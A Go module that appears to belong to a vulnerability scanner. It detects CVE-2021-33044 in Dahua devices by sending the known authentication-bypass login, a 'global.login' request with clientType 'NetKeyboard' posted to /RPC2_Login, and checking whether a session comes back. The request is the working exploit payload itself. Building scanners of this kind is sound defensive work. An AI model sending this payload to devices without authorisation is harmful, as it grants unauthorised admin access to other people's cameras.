package modules

import "encoding/json"

const cve202133044ID = "CVE-2021-33044"

type cve202133044 struct{}

func init() { Register(&cve202133044{}) }

func (m *cve202133044) ID() string       { return cve202133044ID }
func (m *cve202133044) Vendor() string   { return "dahua" }
func (m *cve202133044) Severity() string { return "critical" }
func (m *cve202133044) Description() string {
	return "Dahua identity authentication bypass — crafted NetKeyboard login packet grants an admin session without valid credentials"
}

func (m *cve202133044) Detect(ctx *ScanContext) *Match {
	if !ctx.HasBrand("dahua") {
		return nil
	}
	for attempt := 0; attempt < 2; attempt++ {
		if ev := m.probeRPC2Login(ctx); ev != "" {
			return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
		}
	}
	return nil
}

type rpc2LoginPayload struct {
	Method  string                 `json:"method"`
	Params  map[string]interface{} `json:"params"`
	ID      int                    `json:"id"`
	Session int                    `json:"session"`
}

func (m *cve202133044) probeRPC2Login(ctx *ScanContext) string {
	payload, err := json.Marshal(rpc2LoginPayload{
		Method: "global.login",
		Params: map[string]interface{}{
			"userName":      "admin",
			"password":      "Not Used",
			"clientType":    "NetKeyboard",
			"loginType":     "Direct",
			"authorityType": "Default",
			"passwordType":  "Default",
		},
		ID:      1,
		Session: 0,
	})
	if err != nil {
		return ""
	}
	headers := map[string]string{
		"Accept":           "application/json, text/javascript, */*; q=0.01",
		"Accept-Language":  "zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2",
		"X-Requested-With": "XMLHttpRequest",
		"Origin":           ctx.BaseURL,
		"Referer":          ctx.BaseURL,
		"Connection":       "close",
	}
	resp, body, err := ctx.Post("/RPC2_Login", payload,
		"application/x-www-form-urlencoded; charset=UTF-8", headers)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !looksLikeDahuaLoginSuccess(body) {
		return ""
	}
	return "/RPC2_Login accepted a crafted NetKeyboard login without credentials"
}

func looksLikeDahuaLoginSuccess(body []byte) bool {
	var env struct {
		Result  bool            `json:"result"`
		Session json.RawMessage `json:"session"`
		Params  json.RawMessage `json:"params"`
	}
	if err := json.Unmarshal(body, &env); err != nil {
		return false
	}
	if !env.Result {
		return false
	}
	if len(env.Session) == 0 || string(env.Session) == "null" {
		return false
	}
	if len(env.Params) == 0 || string(env.Params) == "null" {
		return false
	}
	return true
}
